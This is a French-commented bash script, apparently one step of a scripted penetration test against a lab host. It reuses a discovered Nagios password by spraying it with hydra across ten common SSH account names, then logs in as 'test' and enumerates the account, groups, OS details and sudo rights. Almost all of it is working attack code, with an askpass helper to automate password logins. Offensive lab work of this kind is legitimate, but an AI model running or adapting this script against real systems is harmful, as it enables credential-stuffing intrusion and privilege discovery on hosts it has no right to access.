#!/usr/bin/env bash
# 04 — Réutilisation du mot de passe sur SSH et énumération du compte test.
# Prérequis : NAGIOS_PASS (mot de passe découvert) et éventuellement SSH_PASS.
# Usage : NAGIOS_PASS=... SSH_PASS=... ./04-acces-ssh-test.sh
set -euo pipefail

TARGET="${TARGET:-192.168.99.12}"
SSH_USERS="${SSH_USERS:-root ubuntu admin wazuh nagios nagiosadmin user test debian kali}"
SSH_PASS="${SSH_PASS:-${NAGIOS_PASS:-}}"
: "${SSH_PASS:?définir NAGIOS_PASS ou SSH_PASS}"

ASKPASS="$(mktemp /tmp/askpass-ssh-XXXXXX.sh)"
USERS_FILE="$(mktemp /tmp/ssh-users-XXXXXX.txt)"
trap 'rm -f "${ASKPASS}" "${USERS_FILE}"' EXIT
printf '#!/bin/sh\nprintf "%%s\\n" "%s"\n' "${SSH_PASS}" > "${ASKPASS}"
chmod 700 "${ASKPASS}"
export SSH_ASKPASS="${ASKPASS}" SSH_ASKPASS_REQUIRE=force

run_ssh() {
  setsid -w ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
    -o PreferredAuthentications=password -o PubkeyAuthentication=no \
    -o ConnectTimeout=8 "${SSH_USER:-test}@${TARGET}" "$@" 2>/dev/null
}

echo "# $(date -Is) — réutilisation du mot de passe et accès SSH"
echo "## 1. Essai du mot de passe sur 10 comptes SSH"
printf '%s\n' ${SSH_USERS} > "${USERS_FILE}"
echo "\$ hydra -L ssh_users.txt -p '<mot de passe>' -t 4 -f -I ssh://${TARGET}"
hydra -L "${USERS_FILE}" -p "${SSH_PASS}" -t 4 -f -I -o /tmp/hydra-ssh-out.txt \
  "ssh://${TARGET}" 2>&1 | sed -E 's/(login: [^ ]+ +)password: .*/\1password: <masqué>/' | tail -n 10 || true

echo
echo "## 2. Session SSH obtenue (compte test)"
SSH_USER=test run_ssh 'id; hostname; groups; getent group sudo; head -3 /etc/os-release; uname -r' || true
echo
echo "\$ sudo -S -l (mot de passe fourni via stdin)"
printf '%s\n' "${SSH_PASS}" | setsid -w ssh -o StrictHostKeyChecking=no \
  -o UserKnownHostsFile=/dev/null -o PreferredAuthentications=password \
  -o PubkeyAuthentication=no -o ConnectTimeout=8 "test@${TARGET}" \
  "sudo -S -l" 2>/dev/null | sed -E '1s/^\[sudo\].*$/[sudo] mot de passe saisi (masqué)/' || true
